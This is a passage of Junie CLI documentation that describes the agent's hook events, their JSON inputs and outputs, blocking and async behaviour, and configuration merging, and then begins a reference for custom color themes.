| `model` | For `type: "model"` | Non-blank model ID to select when a `ModelResolve` entry matches. |
| `effort` | No | Optional reasoning effort wire ID (for example `low`, `medium`, `high`, `xhigh`, `max`) for `type: "model"` on `ModelResolve`. |
| `timeout` | No | Maximum execution time in seconds for a single command. Defaults to 10 for `SessionStart`, `ModelResolve`, `UserPromptSubmit`, `PreToolUse`, and `PermissionRequest`; 600 for `Stop` and `PostToolUse`, 60 for `StopFailure`, and 2 for `SessionEnd`. Note: for `SessionEnd`, the *total* dispatch budget across all matched entries is capped at 10 seconds; for `StopFailure` it is capped at 60 seconds. A per-command `timeout` larger than this remaining budget is effectively bounded by the overall budget. |
| `strictJsonOutput` | No | Junie extension. When `true`, non-empty stdout must be a JSON object; invalid or non-object output is treated as a hook failure. Empty stdout remains valid. `ModelResolve` `type: "command"` hooks always require valid JSON on non-empty stdout. For asynchronous hooks, the failure cannot block the triggering action. Defaults to `false`. |
| `blockOnError` | No | Junie extension for synchronous `PreToolUse` and `Stop` hooks. When `true`, command failures are promoted to a block. Defaults to `false` and has no enforcement effect on asynchronous hooks.                                                                                                                                 |
| `async` | No | When `true`, the hook runs in the background and cannot block or affect the triggering action. `systemMessage` is shown to the user only; `additionalContext` is queued and prepended to the agent prompt on the next user submit; `decision` / `permissionDecision` / `continue` are logged and ignored. Ignored with a warning on `ModelResolve`. See [Run hooks in the background](#run-hooks-in-the-background). Defaults to `false`. |

## Triggering events

### SessionStart

Junie fires `SessionStart` once per session with one of the following sources:

| Source | When |
|---|---|
| `startup` | A fresh CLI session starts. |
| `resume` | An existing session is resumed within the same CLI process. |
| `clear` | A new session is started inside the same CLI process (for example, via the `/new` command). |
| `compact` | The agent triggers history compaction inside a running task (the SessionStart hook is dispatched on the synthetic compaction session). |

### ModelResolve

`ModelResolve` selects a model and optional effort for a workflow phase using either an in-process `type: "model"` rule or a `type: "command"` script:

```json
{
  "hooks": {
    "ModelResolve": [
      {
        "id": "my-plan-model",
        "when": {
          "provider": "jetbrains-ai",
          "phase": "plan"
        },
        "hooks": [
          {
            "type": "model",
            "model": "claude-opus-4-6",
            "effort": "high"
          }
        ]
      },
      {
        "when": {
          "scope": "subagent",
          "subagent": "review"
        },
        "hooks": [
          {
            "type": "command",
            "command": "~/.junie/hooks/pick-review-model.sh"
          }
        ]
      }
    ]
  }
}
```

`type: "model"` runs directly in memory without starting a subprocess. A blank or missing `model` is reported as a hook failure.

#### Hook output for ModelResolve (`type: "command"`)

A `type: "command"` hook on `ModelResolve` can print a JSON object to standard output on exit code `0`:

```json
{
  "model": "claude-sonnet-4-6",
  "effort": "medium"
}
```

Empty standard output or `{}` leaves the model unchanged. Non-empty output that is not a JSON object, or a blank `model` value, is reported as a hook failure. Matching hooks run sequentially in list order, and the last `ModelSelection` wins. `async: true` is ignored with a warning because model resolution completes synchronously before the agent starts.

In Goal mode, an explicit `ModelResolve` selection overrides the worker's `modelTier` (the runtime records tier `hook`). When a Goal worker role has no matching hook rule, Review and Plan review use the default reviewer model, while the other worker roles default to the Goal model unless Goal escalates that worker's `modelTier`.

### UserPromptSubmit

Junie fires `UserPromptSubmit` every time the user submits a prompt in the interactive TUI, before the prompt is sent to the model. Hooks may add context, log the prompt, or block the prompt entirely.

Unlike `SessionStart` and `SessionEnd`, `UserPromptSubmit` has no source/reason, so it does not support a `matcher` — every configured entry runs on every prompt.

### PreToolUse

Junie fires `PreToolUse` before each tool call, after the action request is parsed but before the tool executes.
The hook can inspect or modify the tool input, add context for the model, request user confirmation, or block the tool entirely.

The `matcher` is matched against the **tool name** as seen by the model (e.g. `Bash`, `Write`, `Read`, `Edit`, `Glob`, `Grep`).
Omitting the matcher runs the hook for every tool call.

#### Hook output for PreToolUse

A `PreToolUse` hook may return a JSON object on standard output to influence what happens next:

```json
{
  "decision": "allow",
  "reason": "human-readable reason shown to the user on block or ask",
  "updatedInput": { "command": "ls -la" },
  "additionalContext": "text added to the model context window"
}
```

Supported decisions:

| Decision | Effect |
|---|---|
| `allow` (or omitted) | The tool runs with its original (or updated) input. |
| `ask` | Junie pauses and asks the user to confirm before the tool runs. `reason` and `updatedInput` are forwarded to the confirmation prompt. |
| `block` or `deny` | The tool is not executed. The model receives an error message with the `reason`. |

For `PreToolUse`, returning `"continue": false` stops the run instead of calling the tool. Its `stopReason`, when present, is surfaced as the task failure reason.

If the hook exits with code `2`, the tool is blocked regardless of any output. Other non-zero exit codes are logged as a warning and the tool proceeds normally by default.
Set the Junie extension `blockOnError` to `true` to fail closed for synchronous `PreToolUse` hooks: a non-zero exit other than `2`, timeout, launch or unexpected error, or hook command configuration error blocks the tool with the failure reason. Set `strictJsonOutput` to `true` separately if non-empty stdout must be a JSON object; this validation failure is also blocked when `blockOnError` is enabled. Empty stdout remains valid for exit-code-only guards.
`blockOnError` also makes a synchronous `Stop` hook block submission on command failures, including timeouts. It has no enforcement effect on asynchronous hooks.

`updatedInput` replaces the tool's input with the provided JSON object.
`additionalContext` injects additional text into the model context for that turn.
If the hook output is not valid JSON, the raw stdout is treated as `additionalContext` by default. With `strictJsonOutput` enabled, non-empty stdout that is not a JSON object is a hook failure; `blockOnError` independently controls whether that failure blocks synchronous `PreToolUse` or `Stop` hooks.

### PostToolUse

Junie fires `PostToolUse` right after a tool call **completes successfully**. The tool has already run, so the hook cannot block it; use it to run a linter, formatter, or test on what changed and give the agent feedback.

`PostToolUse` does not fire when:

* the tool call failed, returned an error result, or threw (a future `PostToolUseFailure` hook will cover these). A shell command that ran and exited with a non-zero code is not a failed tool call: `PostToolUse` fires, and `tool_response.exit_code` carries the code;
* a `PreToolUse` hook blocked the call, or the user denied a `PreToolUse` `ask` confirmation;
* the user or a `PermissionRequest` hook rejected the tool's own permission prompt, so the tool never ran.

The `matcher` is matched against the same **tool name** as for `PreToolUse` (e.g. `Bash`, `Write`, `Edit`, `apply_patch`). `tool_input` is the input the tool actually ran with, including any `updatedInput` from a `PreToolUse` hook. For file tools (`Read`, `Write`, `Edit`), a relative `tool_input.file_path` is resolved against the agent's current directory, so it is always absolute.

Some models edit files with Junie's `apply_patch` tool, which can change several files in one call. It is reported as `tool_name: "apply_patch"` with the raw `patch` input, the same as for `PreToolUse`, so an `Edit|Write` matcher does not match it; add `apply_patch` to the matcher to cover it.

#### Hook output for PostToolUse

```json
{
  "decision": "block",
  "reason": "src/Foo.kt:3 unused import",
  "hookSpecificOutput": {
    "hookEventName": "PostToolUse",
    "additionalContext": "text added next to the tool result",
    "updatedToolOutput": "replacement for the tool output"
  }
}
```

| Output | Effect |
|---|---|
| `decision: "block"` + `reason` | The `reason` is sent to the agent as feedback (see below). The tool call is **not** marked as failed, the agent still sees the original output, and the remaining matching hooks still run. |
| Exit code `2` | Same as `decision: "block"`: standard error is sent to the agent as feedback. |
| `additionalContext` | Appended to the tool result. Plain (non-JSON) stdout is treated as `additionalContext`. |
| `updatedToolOutput` / `updatedMCPToolOutput` | Replaces the tool output the agent sees. A non-string value is sent as JSON text. If several hooks set it, the last one wins. |
| `systemMessage` | Shown to the user in the TUI as `PostToolUse hook: <message>`. It is not sent to the agent. |
| Other non-zero exit code | Logged and shown as a TUI error message. The tool result is unchanged. |
| `continue: false` | Logged and shown as a TUI error message. It does not stop the agent. |

Every matching hook runs, even after one of them reports feedback, and the feedback from all of them is combined. Junie delivers it to the agent as a separate message after the tool results, wrapped in `<post_tool_use_hook_feedback>` tags and marked as coming from a hook you configured, so the agent treats it as your instruction. Tool output cannot produce this message, so a file or web page that imitates the tag is not treated as hook feedback. Additional context is appended to the tool result in `<additional_context>` tags.

Example: lint every file the agent writes or edits.

```json
{
  "hooks": {
    "PostToolUse": [
      {
        "matcher": "Edit|Write",
        "hooks": [
          { "type": "command", "command": "f=$(jq -r .tool_input.file_path); ktlint \"$f\" 1>&2 || exit 2" }
        ]
      }
    ]
  }
}
```

### Stop

Junie fires `Stop` synchronously right before the agent transitions a task to a successful submission, so a hook can let it proceed, block the submission with a textual reason that is fed back to the agent as context (causing a retry), or hard-halt the task.

Setting `blockOnError` to `true` on a synchronous `Stop` hook blocks submission with a retry for command failures such as non-zero exits, timeouts, and strict JSON-output violations. Invalid hook configuration (unsupported type, missing command, or invalid timeout) and failures to launch the process hard-halt instead, without asking the agent to retry; without `blockOnError`, these are diagnostic and submission proceeds, except that exit code `2` always blocks. A missing executable invoked through the shell normally produces a non-zero exit and remains a retryable command failure.

Stop hooks do not run for chat-type tasks. They are enforced uniformly in both interactive and batch (`-p` / non-interactive) modes; the per-task block cap (see [Stop hook blocking and retries](#stop-hook-blocking-and-retries)) is the only safeguard against runaway loops.

Stop does not support `matcher` — every configured entry runs on every transition.

### PermissionRequest

Junie fires `PermissionRequest` whenever it is about to show a permission dialog asking the user to approve a sensitive action. Hooks can suppress the dialog by automatically allowing or denying the action.

The matcher is evaluated against the **tool name** for the action:

| Tool name | Actions |
|---|---|
| `Bash` | Terminal commands, run tests, run app, preview, build, clear app data |
| `Edit` | Editing files (build scripts, config files, general file modifications) |
| `Read` | Reading files outside the project or secret files |
| MCP tool name | MCP tool calls (matched against the tool name, e.g. `github`) |

A hook that exits successfully (exit code 0) without a blocking decision **automatically approves** the action — the permission dialog is skipped.
A hook that blocks (exit code 2 or `decision: "block"` / `decision: "deny"` in stdout) **automatically denies** the action.
If no hook matches, or a hook fails with a non-zero exit (other than 2), Junie falls back to showing the normal permission dialog (with a warning notification if the hook failed).

`PermissionRequest` supports matchers — use them to scope hooks to specific tools.

### StopFailure

Junie fires `StopFailure` once per agent turn when the LLM/API call backing that turn ends in a documented failure (rate limit, billing error, authentication failure, model refusal, etc.). Use it to send alerts, page on-call, log the event, or run cleanup scripts.

`StopFailure` is **observability-only**: it has no decision control. Output and exit code from the hook process are ignored — `decision: block` and `continue: false` are demoted to TUI failure notifications and **cannot** retry or abort the agent (which is already exiting). Stdin carries `hook_event_name`, `error` (the matcher target), and `error_details` (the underlying failure description); the field names follow Claude Code's `StopFailure` wire protocol so a Claude-style hook script can be reused.

Catch-all LLM failure wrappers map to `unknown`. Tool-execution failures, project pre-flight / shell-setup failures, and user-cancellations do **not** trigger `StopFailure`; tool errors will be covered by a future `PostToolUseFailure` hook. The catch-all `unknown` bucket also covers internal `UnexpectedException` wrappers, so it is possible (though rare) for a Junie-side bug — not a real provider failure — to fire `StopFailure` with `error=unknown`; alerting rules that page on `unknown` should account for this.

Dispatch is non-blocking only in the interactive TUI host: there `StopFailure` is fire-and-forget — the agent surfaces the failure to the user immediately and the hook (bounded by the 60s overall budget) runs in the background. In the batch (`-p` / non-interactive) and server hosts the agent is already exiting, so there is no scope to launch into; the hook runs **synchronously** and the process waits up to 60s for it to finish (or be killed by `withTimeoutOrNull`) before the failing exception is re-thrown. Long-running on-call / paging hooks must therefore not exceed this budget if you rely on them completing before the batch process exits.

`StopFailure` is matched against the `error` wire value. The 9 values are:

| `error` | When |
|---|---|
| `rate_limit` | The provider returned a rate-limit error (typically HTTP 429). |
| `authentication_failed` | The provider rejected the API key or token (typically HTTP 401). |
| `billing_error` | The account billing state prevents the call (payment required, cost cap hit, etc.). |
| `invalid_request` | The provider rejected our request shape (malformed JSON, unsupported parameter, …). |
| `server_error` | The provider returned a 5xx, timed out, or the connection was dropped. |
| `max_output_tokens` | The model hit its output token / context limit. |
| `unknown` | An LLM-side failure that did not match any of the above. |
| `model_refused` | The model declined to complete the request (safety mechanisms). Junie-specific. |
| `country_forbidden` | The provider refused the call because of the caller's country. Junie-specific. |

A `matcher` like `"rate_limit"` runs only on rate-limit failures; `"rate_limit|server_error|model_refused"` runs on all three; omitting `matcher` runs on every error type.

### SessionEnd

Junie fires `SessionEnd` whenever a session terminates, with one of the following reasons:

| Reason | When |
|---|---|
| `prompt_input_exit` | The interactive TUI is exiting (user pressed Ctrl+C, `/exit`, or `/quit`). |
| `other` | A batch (`-p`) or non-interactive task finishes, an ACP session closes, or the ACP client disconnects (stdin closes or the parent process exits) while sessions are still open. |
| `logout` | The user explicitly signs out from the TUI account screen ("Sign out"). The hook is dispatched in the background when sign-out is requested and does not block navigation — it may run concurrently with credential clearing, and any failure notifications surface after the fact. |

> In the interactive TUI, switching away from a session — via `/new`, a `/history` selection, or any other session switch — does **not** end the outgoing session: it continues running in the background and its `SessionEnd` hook is **not** fired on the switch. `SessionEnd` is dispatched only when the session actually terminates (`prompt_input_exit`, `logout`, or `other` for batch and ACP). The `clear` and `resume` reasons are reserved in the `SessionEndHookReason` enum but are not currently dispatched in any host.

Hooks are currently triggered from the interactive TUI host (`SessionStart`, `UserPromptSubmit`, `PreToolUse`, `PostToolUse`, `Stop`, `StopFailure`, `SessionEnd`, `PermissionRequest`), the batch host (`SessionStart`, `PreToolUse`, `PostToolUse`, `Stop`, `StopFailure`, `SessionEnd`), and ACP (`SessionStart`, `PreToolUse`, `SessionEnd`). The Server host has been removed.

You can scope a hook to a specific source or reason using `matcher`. For example, `"matcher": "startup"` runs the hook only on a fresh start, while `"matcher": "startup\|resume"` runs it on both. Omitting `matcher` is equivalent to matching every value.

## Hook input

Each hook receives a single line of JSON on standard input. The examples below list the event-specific fields; they are illustrative rather than an exhaustive contract, and more fields may be present.

```json
{"hook_event_name":"SessionStart","session_id":"…","cwd":"/path/to/working/dir","project_path":"/path/to/project","source":"startup"}
```

`SessionStart` and `UserPromptSubmit` payloads also carry `cwd`, plus `session_id` and `project_path` when the session provides them.

For `ModelResolve`, `type: "command"` hooks receive the active resolution context alongside the common session fields:

```json
{"hook_event_name":"ModelResolve","session_id":"…","cwd":"/path/to/working/dir","project_path":"/path/to/project","phase":"plan","scope":"top_level","agent":"plan","provider":"jetbrains-ai","session_mode":"classic","has_plan":false,"interactive":true}
```

Fields whose runtime value is `null` (such as `phase` or `subagent` when not applicable) are omitted from the JSON object.

For `UserPromptSubmit`, the payload carries the prompt text alongside the same session fields:

```json
{"hook_event_name":"UserPromptSubmit","session_id":"…","cwd":"/path/to/working/dir","project_path":"/path/to/project","prompt":"…"}
```

For `PreToolUse`, the payload carries the tool name and its full input:

```json
{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"sleep 60","run_in_background":false,"timeout":30}}
```

For `PostToolUse`, the payload also carries the tool result, the tool call id, and the tool execution time in milliseconds (excluding `PreToolUse` hooks and confirmation prompts):

```json
{"hook_event_name":"PostToolUse","tool_name":"Write","tool_input":{"file_path":"/path/to/Foo.kt","content":"…"},"tool_response":{"output":"…","filePath":"/path/to/Foo.kt"},"tool_use_id":"call_…","duration_ms":12}
```

`tool_response` always has `output` (the tool's text result) when the tool returned text, plus `json`, `structured_output`, and `images` (the number of images; image data is never sent) when present. Some tools also get Claude Code-compatible keys: `filePath` for `Write` and `Edit`, and `stdout` / `stderr` / `interrupted` / `isImage` for `Bash`. Junie merges a command's stdout and stderr, so for `Bash` all output is in `stdout` and `stderr` is always empty. For shell commands (`Bash` and `powershell`) that finished, `tool_response.exit_code` is the command's real exit code. It is absent when the command timed out or was started in the background.

For `SessionEnd`, the payload uses `reason` instead of `source`:

```json
{"hook_event_name":"SessionEnd","reason":"prompt_input_exit"}
```

For `Stop`, the payload carries the agent's submission text and a retry flag:

```json
{"hook_event_name":"Stop","stop_hook_active":false,"last_assistant_message":"…"}
```

`stop_hook_active` is `true` on every re-run that follows a previous Stop block in the same task; `false` on the first dispatch. When the agent's submission text is empty, `last_assistant_message` is sent as an empty string (not the literal word `Empty`).

For `PermissionRequest`, the payload describes the action that triggered the permission dialog:

```json
{"hook_event_name":"PermissionRequest","tool_name":"Bash","tool_input":{},"permission_reason":"…"}
```

`tool_name` is the tool category (`Bash`, `Edit`, `Read`, or an MCP tool name). `tool_input` contains the full serialized action, and `permission_reason` explains why the permission dialog was raised.

For `StopFailure`, the payload carries the matched error class and the underlying failure description:

```json
{"hook_event_name":"StopFailure","error":"rate_limit","error_details":"429 Too Many Requests"}
```

`error` is the matcher target (one of the 9 values listed in the [StopFailure](#stopfailure) section). `error_details` is always present, but its source depends on the underlying failure category: for `rate_limit` it is the dynamic provider response (e.g. the body of a 429), for `model_refused` and `country_forbidden` it is the model-refusal / refusal text, and for failure categories that do not carry a runtime message (`authentication_failed`, `billing_error` from `CostExceeded`, `invalid_request`, `server_error` from `InferenceServerTimeout` / `BadResponseException`, `max_output_tokens`, `unknown` from `UnexpectedException`) it is a static description of the failure class rather than a provider-supplied string.

The field names match Claude Code's `StopFailure` wire protocol, so the same hook script can be shared between agents.


## Run hooks in the background

By default, a hook blocks the triggering action until it completes — the prompt waits for `UserPromptSubmit`, the tool waits for `PreToolUse`, and so on. For long-running tasks (test suites, deployments, external API calls) set `"async": true` on the hook command to run it in the background while the agent keeps working.

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Write|Edit",
        "hooks": [
          {
            "type": "command",
            "command": "${HOME}/.junie/hooks/run-tests-async.sh",
            "async": true,
            "timeout": 300
          }
        ]
      }
    ]
  }
}
```

### How async hooks behave

* The triggering action proceeds **immediately**; the hook starts in the background. The agent never waits for it.
* `decision`, `permissionDecision`, and `continue` in the hook's output have **no effect** — by the time the hook finishes, the action it would have controlled has already happened. They are logged and ignored.
* `systemMessage` is shown in the TUI as `<Event> hook: <message>` when the hook completes, but it is **not** delivered to the agent.
* `additionalContext` is **queued in memory** and prepended to the agent prompt on the **next user submit** (matching Claude Code's "delivered on the next conversation turn" semantics). It is not retroactively injected into the in-flight task. If the session ends or the user starts a new session before the next submit, queued context for that session is lost.
* If the hook process times out (`timeout` field) or exits with a non-zero code, the failure is published as a TUI notification — async hooks are not silent.
* The `timeout` field is honoured the same as for sync hooks; the default is 10 seconds when omitted (600 seconds for `Stop` and `PostToolUse`).
* If the `UserPromptSubmit` hook blocks the prompt (`decision: block`), already-queued async context from previous turns is restored and will reach the next successful submit.

### When not to use it

Use async only when the hook is genuinely advisory and the agent should not wait for its verdict. A `PreToolUse` lint check that you want to **block** a write on must stay synchronous: async cannot deny the tool.

> `SessionStart`, `SessionEnd`, and `StopFailure` already run in the background at the executor level — Junie never waits for them. The `async` field has no effect on these events: setting `async: false` does **not** make them synchronous, and setting `async: true` does **not** change their behaviour either. On `ModelResolve`, `async: true` is ignored with a warning and the hook always runs synchronously.

## Failure handling

For `SessionStart`, output and exit status do not block startup:

* Standard output and standard error are captured and logged at debug level. If a hook fails, captured output can be included in TUI error details, but it is not stored in session history.
* A non-zero exit code is logged as a warning and shown as a TUI error message. Junie continues to start.
* If the command exceeds its `timeout`, it is force-killed, logged as a warning, and shown as a TUI error message. Junie continues to start.
* Invalid hook configuration, such as an unsupported `type`, invalid `matcher`, or non-positive `timeout`, is shown as a TUI error message. Junie continues to start.

`SessionStart` hook failures do not abort startup; use the TUI system message and logs to diagnose them. Other hook events follow their own enforcement behavior described above.

## Stop hook blocking and retries

A `Stop` hook can request the agent to retry submission by:

* Exiting with status code `2`. The command's stderr is fed back to the agent as the block reason; if stderr is empty, a generic "blocked with exit code 2" message is used.
* Printing `{"decision":"block","reason":"…"}` to stdout on a successful exit. The `reason` is appended to the agent's state as an observer message so the agent can address the issue and submit again.
* Setting `blockOnError: true` on the hook command and failing (other than the already-blocking exit code `2`), timing out, or failing to launch. The failure reason is fed back to the agent.

To guard against infinite block loops, the agent stops dispatching the Stop hook after 8 consecutive blocks within the same task and a system message is published. Override the limit with the `JUNIE_STOP_HOOK_BLOCK_CAP` environment variable; set it to `0` to disable the cap.

A `Stop` hook can request a hard halt (no retry, the task ends with a failure exit status) by printing `{"continue":false,"stopReason":"…"}` to stdout on a successful exit. `continue: false` takes precedence over `decision: "block"`. Hard halts apply uniformly in interactive and batch mode: the task ends with a failure exit status.

A `Stop` hook can send messages on a successful exit through two distinct JSON fields:

* `{"hookSpecificOutput":{"additionalContext":"…"}}` (or a top-level `additionalContext`) — agent-facing payload, not shown in the TUI. Delivered to the agent as observer-message feedback in three cases: a `block` (retry), a `continue: false` hard-halt, **and** on a plain successful exit — in the latter case the conversation continues as non-error feedback (Claude parity). When the hook only emits `additionalContext` without `decision: block`, the agent runs one extra step with the context attached and then submits. The shared `JUNIE_STOP_HOOK_BLOCK_CAP` counter bounds runaway continuations the same way it bounds blocks.
* `{"systemMessage":"…"}` — user-facing payload. The `Stop` executor does not currently surface it in the TUI.

Both fields are accumulated across all hooks that ran in the chain.

## Packaging hooks in an extension

Extensions can ship hooks alongside skills, MCP servers, and commands. Place a `hooks/hooks.json`
file at the extension root (Claude plugin layout). The file uses the same schema as the `hooks`
object in `config.json`, optionally wrapped as `{ "hooks": { ... } }`:

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [
          {
            "type": "command",
            "command": "\"${CLAUDE_PLUGIN_ROOT}\"/scripts/guard.sh"
          }
        ]
      }
    ]
  }
}
```

Use `${CLAUDE_PLUGIN_ROOT}` or `${JUNIE_EXTENSION_ROOT}` to reference files inside the installed
extension directory. Both expand to the extension cache path when the extension is loaded.

Extension hooks become active only after the extension is installed through `/extensions`
(user or project scope). They are not loaded from an untrusted project-local `config.json`.

## Merging hooks across configuration files

When multiple configuration files define hook entries for the same event, all entries from all files are concatenated.
Higher-priority files do not override lower-priority files; their entries are appended.

Trusted sources that participate in hook merging:

* User configuration (`~/.junie/config.json`), explicit `--config-location` files, and `JUNIE_PROXY_CONFIG`
* Hooks packaged in installed extensions (`hooks/hooks.json`)

Default project-local `hooks` entries in `<project>/.junie/config.json` are skipped and reported as a hook configuration warning.

Merge order depends on the event:

* **`ModelResolve`**: extension hooks (`hooks/hooks.json` in extension enablement order) → `~/.junie/config.json` → `--config-location` files → `JUNIE_PROXY_CONFIG`. Because matching `ModelResolve` hooks run in list order and the last selection wins, user, explicit config, and environment rules override extension defaults.
* **All other events**: configuration-file hooks (`~/.junie/config.json` → `--config-location` → `JUNIE_PROXY_CONFIG`) first, then extension hooks (in extension enablement order).

Live edits to `~/.junie/config.json` or `--config-location` files reload automatically across open sessions while keeping `JUNIE_PROXY_CONFIG` hooks merged on top.

For the configuration precedence order, see [Configuration files](Junie-CLI-configuration.md#configuration-precedence).

## Limitations

* The supported events are `SessionStart`, `ModelResolve`, `UserPromptSubmit`, `PreToolUse`, `PostToolUse`, `Stop`, `StopFailure`, `PermissionRequest`, and `SessionEnd`.
* `UserPromptSubmit` is currently triggered only from the interactive TUI; batch and ACP do not invoke it.
* `SessionStart`, `PreToolUse`, `PostToolUse`, `Stop`, `StopFailure`, `PermissionRequest`, and `SessionEnd` are currently triggered from the interactive TUI and batch hosts.
* ACP triggers `SessionStart`, `PreToolUse`, and `SessionEnd`; it does not invoke `PostToolUse`, `Stop`, `StopFailure`, or `PermissionRequest`.
* The Server host has been removed.
* `StopFailure` is observability-only — it cannot block, retry, or abort the agent. Output and exit code are ignored; `decision: block` and `continue: false` are demoted to TUI failure notifications.
* `StopFailure` fires only on classified LLM/API failures (the 9 `error` values listed in the [StopFailure](#stopfailure) section). Tool-execution failures, project pre-flight / shell-setup failures, and user-initiated cancellations do not fire it; the tool-error surface will be covered by a future `PostToolUseFailure` hook.
* `type: "model"` is supported on `ModelResolve` only; all other events support only `type: "command"`.
* Hooks within a single entry run sequentially. Parallel execution is not supported.
* `SessionEnd` hooks cannot block session termination, even if they return a non-zero exit code or `decision: block` in their stdout.
* `SessionEnd` dispatch has a total budget of 10 seconds across all matched entries combined; a longer per-command `timeout` will be effectively bounded by this overall budget.
* `Stop` hooks do not run for chat-type tasks.
* `blockOnError` is a Junie extension and is honoured for synchronous `PreToolUse` and `Stop` hooks only. It is ignored on other events to avoid silently blocking prompt submission or session lifecycle.
* The `Stop` stdin contains only `hook_event_name`, `stop_hook_active`, and `last_assistant_message`.
* On `/new` or any other interactive session switch, the outgoing session is not terminated — it continues running in the background, so its `SessionEnd` hook is **not** dispatched on the switch. Only the incoming session's `SessionStart` hook fires (with `source: clear` for a fresh `/new`, `source: resume` for a cold-loaded resumed id). Re-foregrounding a session that is already live in the same CLI process fires no hooks at all — neither `SessionStart` nor `SessionEnd`.
* Hook output is discarded for `SessionEnd`. For `PreToolUse`, `additionalContext` is added to the model context and `updatedInput` can replace the tool's input for that call. For `PostToolUse`, `additionalContext` is appended to the tool result, block feedback is sent as a separate message after the tool results, and `updatedToolOutput` replaces the tool output. Feedback from a `PostToolUse` hook on the final `submit` call is not delivered, because the task has already ended.
* The `SessionStart`/`UserPromptSubmit`/`SessionEnd` executors log `continue: false` as a failure but do not yet halt the session, cancel the prompt, or abort startup. `Stop` and `PreToolUse` map it to a task abort.
* `additionalContext` on stdout — agent-facing, never published to the TUI. For **sync** hooks: `UserPromptSubmit` prepends it to the prompt; `Stop` folds it into the agent's observer message on block / hard-halt retries **and** on a plain successful exit (Claude-style continue, see [Stop hook blocking and retries](#stop-hook-blocking-and-retries)); `PreToolUse` adds it to the model context for that tool step; `PostToolUse` appends it to the tool result; `SessionStart`, `SessionEnd`, and `PermissionRequest` ignore it. For **async** hooks (`async: true`): the field is queued and prepended to the next user submit regardless of the originating event.
* `systemMessage` on stdout — user-facing TUI info message, published as `<Event> hook: <message>`. For **sync** hooks it is honoured by the `SessionStart`, `SessionEnd`, `UserPromptSubmit`, and `PostToolUse` executors. For **async** hooks it is published on completion for any event that supports `async: true`.
* `PermissionRequest` hooks fire for all permission dialogs regardless of whether the agent triggered the action autonomously or the user requested it directly.

#### Color themes

# Color themes

<show-structure for="chapter" depth="2" />

<tldr>
  <p>Pick a theme: <code>/themes</code></p>
  <p>Custom themes: <code>~/.junie/themes/&lt;name&gt;.json</code></p>
</tldr>

Junie CLI includes three built-in themes and lets you create custom themes using JSON files. Themes control the colors used in the interface, diffs, and Markdown responses. They do not change your terminal's color scheme.

## Built-in themes

- **Auto**: automatically selects the dark or light theme based on your terminal or operating system settings. It also uses the background color reported by your terminal, so Junie CLI blends in with your terminal theme.
- **Dark**: a dark theme with its own background color.
- **Light**: a light theme with its own background color.

To switch themes, run `/themes`, select a theme, and press <shortcut>Enter</shortcut>. Custom themes appear after the built-in themes in the list. You can also change the theme using the **Theme** setting in `/settings`.

## Create a theme

1. Create a `themes` folder in the Junie CLI home directory. The default path is `~/.junie/themes`. If the [`JUNIE_HOME`](Environment-variables.md) environment variable is set, use `$JUNIE_HOME/themes` instead.
2. Add a JSON file to the folder. The file name without the `.json` extension becomes the theme name. For example, `nord.json` appears as `nord` in the list. The names `auto`, `dark`, and `light` are reserved for the built-in themes.
3. Restart Junie CLI. Theme files are loaded only at startup.
4. Run `/themes` and select your theme.

The following example inherits the built-in dark theme and overrides a few colors:

```json
{
  "extends": "dark",
  "defs": {
    "frost": "#88C0D0",
    "green-300": "#A3BE8C"
  },
  "theme": {
    "primary": "frost",
    "accent": "#81A1C1",
    "background": "#2E3440"
  }
}
```

## Theme file format

A theme file is a JSON object with the following top-level keys:

- **`extends`**: an optional base theme, either `"dark"` or `"light"`. Tokens you do not specify inherit their values from this theme.
- **`defs`**: an optional object containing named color definitions. You can reference these colors in `theme` and in other definitions.
- **`theme`**: an object that maps [tokens](#tokens) to colors.

Other top-level keys are not supported.

### Colors

Specify each color as a string in one of two formats:

- **Hex color**: a six-digit hex value in `#RRGGBB` format, such as `"#88C0D0"`. The short form (`#RGB`) and values with an alpha channel (`#RRGGBBAA`) are not supported.
- **Reference**: the name of a color defined in `defs` or in the [palette](#palette), such as `"frost"` or `"blue-500"`.

Numbers, objects, and strings in other formats are not accepted. Each theme file defines a single color scheme. To provide both dark and light versions of a theme, create a separate file for each.

### Inheritance and color definitions

If you specify `extends`, you only need to set the tokens you want to change. Otherwise, you must define every token. Junie CLI reports any missing tokens when it loads the file.

A color definition with the same name as a palette color overrides that color throughout the theme, including inherited tokens. For example, `"green-300": "#A3BE8C"` changes every inherited token that uses `green-300`. In the dark theme, these include `success` and `cursorBackground` (the prompt caret).

Color definitions can reference other definitions and palette colors. Circular references, where a definition refers to itself directly or through other definitions, are not allowed.

## Palette

You can reference these colors by name in any theme file. The `dark` and `light` columns in the [token tables](#tokens) show which palette colors the built-in themes use.

| Name | Color |
|------|-------|
| `gray-0` | `#FFFFFF` |
| `gray-50` | `#F7F8F9` |
| `gray-100` | `#EEEEEE` |
| `gray-150` | `#DEDFE0` |
| `gray-200` | `#C6C6C7` |
| `gray-400` | `#9E9E9E` |
| `gray-500` | `#666666` |
| `gray-700` | `#424447` |
| `gray-800` | `#3A3A3A` |
| `gray-850` | `#2C2E31` |
| `gray-900` | `#212326` |
| `gray-925` | `#141516` |
| `gray-950` | `#121212` |
| `red-900` | `#4D1D1D` |
| `red-800` | `#5F3434` |
| `red-600` | `#D70000` |
| `red-400` | `#FF5F5F` |
| `red-200` | `#F2CCCC` |
| `red-100` | `#FFD7D7` |
| `yellow-600` | `#CB9434` |
| `yellow-200` | `#FFD75F` |
| `orange-500` | `#FF8700` |
| `orange-300` | `#FFAF5F` |
| `green-brand` | `#48E054` |
| `green-900` | `#1D4129` |
| `green-800` | `#284B34` |
| `green-600` | `#00AF5F` |
| `green-300` | `#5FD787` |
| `green-200` | `#CCE9D6` |
| `green-100` | `#D7F5E1` |
| `blue-800` | `#134388` |
| `blue-500` | `#0087FF` |
| `blue-300` | `#5FAFFF` |
| `blue-200` | `#9AD4FF` |
| `indigo-300` | `#8787FF` |
| `indigo-500` | `#5F5FFF` |
| `purple-600` | `#AF5FAF` |
| `purple-300` | `#D787D7` |
{width="706"}

## Tokens

Tokens control the colors of specific interface elements. Use token names as keys in the `theme` object.

### Interface

| Token | Used for | `dark` | `light` |
|-------|--------|--------|---------|
| `primary` | Main emphasis: the prompt marker, spinners, and active items. | `green-300` | `green-600` |
| `secondary` | Section headings and mentions of slash commands. | `purple-300` | `purple-600` |
| `accent` | Links, file paths, and shell commands. | `blue-300` | `blue-500` |
